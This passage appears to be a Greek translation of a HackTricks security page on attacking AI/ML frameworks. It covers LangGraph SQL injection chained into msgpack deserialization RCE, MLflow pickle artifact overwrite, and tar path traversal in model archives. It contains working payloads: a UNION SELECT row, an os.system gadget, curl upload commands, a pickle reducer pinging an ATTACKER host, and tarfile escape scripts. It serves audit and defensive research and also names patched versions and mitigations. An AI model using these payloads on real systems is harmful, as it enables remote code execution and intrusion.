#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Δομική SQLi σε φίλτρα μεταδεδομένων

Ένα ευάλωτο μοτίβο SQLite έμοιαζε ως εξής:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Η τιμή δεσμεύεται αργότερα, αλλά το `query_key` συνενώνεται στη **συμβολοσειρά διαδρομής JSON**, οπότε ένα `'` μέσα στο κλειδί του λεξικού βγαίνει από το `'$.{query_key}'` και εισάγει SQL. Το ίδιο ισχύει για **διαδρομές JSON, αναγνωριστικά, τελεστές, `LIMIT` και πεδία TTL**: τα placeholders προστατεύουν μόνο τις τιμές, όχι τη δομική σύνταξη των ερωτημάτων.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. Το `UNION SELECT` μπορεί να στοχεύσει επόμενα σημεία χρήσης, όχι μόνο να κλέψει δεδομένα

Το ερώτημα επιστρέφει τα bytes `type` και σειριοποιημένα `checkpoint`, τα οποία καταναλώνονται αργότερα ως εξής:

```python
self.serde.loads_typed((type, checkpoint))
```

Αυτό σημαίνει ότι μια SQLi στον όρο `WHERE` μπορεί να εισαγάγει μια **πλαστή γραμμή αποτελέσματος**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Αν ο επόμενος κώδικας αναλύει, αποσειριοποιεί, γράφει ή εκτελεί οποιαδήποτε επιλεγμένη στήλη, αντιστοιχίστε αυτές τις στήλες στα σημεία χρήσης τους. Σε αυτή την περίπτωση, η πλαστή γραμμή μετατρέπει την SQLi σε **αποσειριοποίηση ελεγχόμενη από τον εισβολέα**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Τα μη ασφαλή hooks επέκτασης του MessagePack ισοδυναμούν με gadgets κώδικα

Η διαδρομή `msgpack` του LangGraph χρησιμοποιούσε ένα προσαρμοσμένο hook επέκτασης που αποσυσκεύαζε μια ένθετη πλειάδα και εκτελούσε:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Έτσι, ένα αντικείμενο επέκτασης MessagePack που κωδικοποιεί κάτι ισοδύναμο με `("os", "system", "id > /tmp/pwned")` εισάγει το `os`, επιλύει το `system` και εκτελεί την εντολή. Κατά την επισκόπηση πλαισίων AI, ελέγξτε τους **προσαρμοσμένους revivers MessagePack/JSON/pickle** για δυναμικές εισαγωγές, αναστοχασμό ή αυθαίρετη δρομολόγηση κλήσεων συναρτήσεων.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Πρακτικό μοτίβο ελέγχου για πλαίσια agent

Ελέγξτε κάθε είσοδο που ελέγχεται από τον χρήστη και καταλήγει σε:
- API καταχώρισης ιστορικού κατάστασης / μνήμης / αναπαραγωγών / σημείων ελέγχου
- δομημένους κατασκευαστές φίλτρων που δημιουργούν SQL ή τμήματα ερωτημάτων Redis
- προσαρμοσμένους αποσειριοποιητές (`pickle`, `msgpack`, hooks αντικειμένων `json`, κατασκευαστές YAML)
- διαδρομές ανάκτησης που εμπιστεύονται τις εγγραφές που επιστρέφονται από το επίπεδο διατήρησης δεδομένων

Αυτή η συγκεκριμένη αλυσίδα επηρέασε αυτοφιλοξενούμενες εγκαταστάσεις του LangGraph που χρησιμοποιούν checkpointers **SQLite** ή **Redis** , όταν μη έμπιστοι χρήστες μπορούσαν να ελέγχουν το `filter`. Οι διορθωμένες εκδόσεις που αναφέρονται στη γνωστοποίηση ήταν οι `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` και `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Αντικατάσταση τεχνουργήματος MLflow PyFunc με σκοπό την εκτέλεση αυθαίρετου κώδικα μέσω pickle

Ένα MLflow PyFunc που δημιουργείται από ένα `PythonModel` μπορεί να αποθηκεύσει το σειριοποιημένο αντικείμενο ως `python_model.pkl`. Τα μεταδεδομένα του μοντέλου ορίζουν το `mlflow.pyfunc.model` ως φορτωτή, ενώ η υλοποίηση του MLflow χρησιμοποιεί αυτό το όνομα αρχείου για το αποθηκευμένο μοντέλο Python. Κατά συνέπεια, η δυνατότητα εγγραφής στο χώρο αποθήκευσης τεχνημάτων μπορεί να οδηγήσει σε εκτέλεση κώδικα σε άλλη εφαρμογή που φορτώνει αργότερα το μοντέλο.<sup>[[17]](#references)[[18]](#references)</sup>

Η βασική αλυσίδα είναι **δικαίωμα εγγραφής τεχνουργήματος → αντικατάσταση του pickle → πρόκληση επαναφόρτωσής του από καταναλωτή συμπερασμού**. Για ένα πείραμα που χρησιμοποιεί ρίζα `mlflow-artifacts:/...` μέσω διακομιστή μεσολάβησης, απαριθμήστε τη διαδρομή τεχνουργημάτων του πειράματος, της εκτέλεσης και του μοντέλου. Ο διακομιστής παρακολούθησης εκθέτει τις μεθόδους `GET` και `PUT` στο `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Ένας ελάχιστος reducer μπορεί να εκτελέσει μια εντολή μόλις ο καταναλωτής αποσειριοποιήσει το τεχνούργημα μέσω pickle. Η δημιουργία του payload με την έκδοση Python που δηλώνεται στο `MLmodel` αποφεύγει προβλήματα συμβατότητας.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Ενεργοποιήστε τη λειτουργία που **φορτώνει το υπάρχον μοντέλο**, όπως πρόβλεψη, βαθμολόγηση ή ανάπτυξη. Μην κάνετε πρώτα επανεκπαίδευση, καθώς η εκπαίδευση μπορεί να αντικαταστήσει το κακόβουλο τεχνούργημα με ένα νέο μοντέλο. Ένα σφάλμα εφαρμογής δεν αποκλείει την εκμετάλλευση: ο reducer επιστρέφει την ακέραια κατάσταση εξόδου της εντολής αντί για ένα αξιοποιήσιμο μοντέλο. Ξεκινήστε με μια παρατηρήσιμη παρενέργεια, όπως μια κλήση επιστροφής ICMP ή HTTP, και στη συνέχεια αντικαταστήστε την με το τελικό payload.<sup>[[20]](#references)</sup>

Κατά την αξιολόγηση, διακρίνετε το δικαίωμα δημιουργίας μιας εκτέλεσης από το δικαίωμα αντικατάστασης τεχνημάτων που ανήκουν σε άλλη εκτέλεση. Ελέγξτε τον έλεγχο ταυτότητας και τα δικαιώματα ενημέρωσης ανά εκτέλεση, διερευνήστε απρόσμενες τροποποιήσεις του `python_model.pkl` και συμπεριλάβετε την προέλευση και την ακεραιότητα του μοντέλου στα όρια εκτέλεσης. Ο τρέχων κώδικας του MLflow υποστηρίζει επίσης τη ρύθμιση του `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` και συνιστά τεχνουργήματα μοντέλων από κώδικα αντί για φόρτωση δεδομένων cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Εκτεθειμένοι διακομιστές μοντέλων και υποδομές ML

Η φόρτωση ενός κακόβουλου μοντέλου δεν είναι ο μόνος τρόπος εκτέλεσης κώδικα σε υποδομή ML. Τα API υποβολής εργασιών, τα τελικά σημεία επικύρωσης κώδικα και οι λήψεις από μητρώα μοντέλων σε αυτοφιλοξενούμενες υπηρεσίες AI μπορούν να οδηγήσουν σε εκτέλεση κώδικα χωρίς κανένα αρχείο μοντέλου. Δείτε την ενότητα [Εκτεθειμένες αυτοφιλοξενούμενες υπηρεσίες AI](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Μοντέλα σε επιθέσεις Path Traversal

Όπως αναφέρεται σε [**αυτήν την ανάρτηση ιστολογίου**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), οι περισσότερες μορφές μοντέλων που χρησιμοποιούνται από διαφορετικά πλαίσια AI βασίζονται σε αρχεία αρχειοθέτησης, συνήθως `.zip`. Επομένως, ενδέχεται να είναι δυνατή η κατάχρηση αυτών των μορφών για την εκτέλεση επιθέσεων path traversal, οι οποίες επιτρέπουν την ανάγνωση αυθαίρετων αρχείων από το σύστημα στο οποίο φορτώνεται το μοντέλο.<sup>[[16]](#references)</sup>

Για παράδειγμα, με τον ακόλουθο κώδικα μπορείτε να δημιουργήσετε ένα μοντέλο που θα δημιουργήσει ένα αρχείο στον κατάλογο `/tmp` κατά τη φόρτωσή του:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ή, με τον ακόλουθο κώδικα μπορείτε να δημιουργήσετε ένα μοντέλο που θα δημιουργήσει έναν συμβολικό σύνδεσμο προς τον κατάλογο `/tmp` κατά τη φόρτωσή του:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Σε βάθος: αποσειριοποίηση .keras και αναζήτηση gadget στο Keras

Για έναν στοχευμένο οδηγό σχετικά με τα εσωτερικά του .keras, την απομακρυσμένη εκτέλεση κώδικα (RCE) μέσω του επιπέδου Lambda, το ζήτημα αυθαίρετης εισαγωγής στην έκδοση ≤ 3.8 και τον εντοπισμό gadget μετά τη διόρθωση μέσα στη λίστα επιτρεπόμενων, δείτε:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Ιστολόγιο OffSec – «CVE-2024-12029 – Αποσειριοποίηση μη έμπιστων δεδομένων στο InvokeAI»](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Υποβολή διόρθωσης του InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Τεκμηρίωση της λειτουργικής μονάδας Metasploit της Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – ζητήματα ασφαλείας για το torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Ιστολόγιο ZDI – CVE-2025-23298: Απόκτηση απομακρυσμένης εκτέλεσης κώδικα στο NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Ενημερωτικό δελτίο ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Υποβολή διόρθωσης του Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Ευάλωτος φορτωτής πριν από τη διόρθωση (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [PoC κακόβουλου checkpoint (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Φορτωτής μετά τη διόρθωση (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers του Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Απομακρυσμένη εκτέλεση κώδικα με σύγχρονες μορφές και βιβλιοθήκες AI/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Τεκμηρίωση του Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Υποβολή block-list του Hydra (προειδοποίηση για RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Έρευνα της Check Point – Από SQLi σε RCE: εκμετάλλευση του checkpointer του LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Μετατρέποντας σφάλματα Archive Slip σε πολύτιμες ανταμοιβές για ευπάθειες AI/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Ενημερωτικό δελτίο της Snyk και απόδειξη ιδέας PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Πηγαίος κώδικας MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – τελικά σημεία λήψης και μεταφόρτωσης τεχνουργημάτων](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Ταξινομία αποφυγής στατικού σαρωτή MLTracer της Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Ανίχνευση κακόβουλων μοντέλων με το MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Υλοποίηση του PyTorch storage `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Αντιστοίχιση συμβατότητας `find_class` του pickle στο CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Αντιστοίχιση εισαγωγών `_compat_pickle` του CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load του PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Μονάδα HTTP access του Nginx: κανόνες allow/deny πρώτης αντιστοίχισης](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
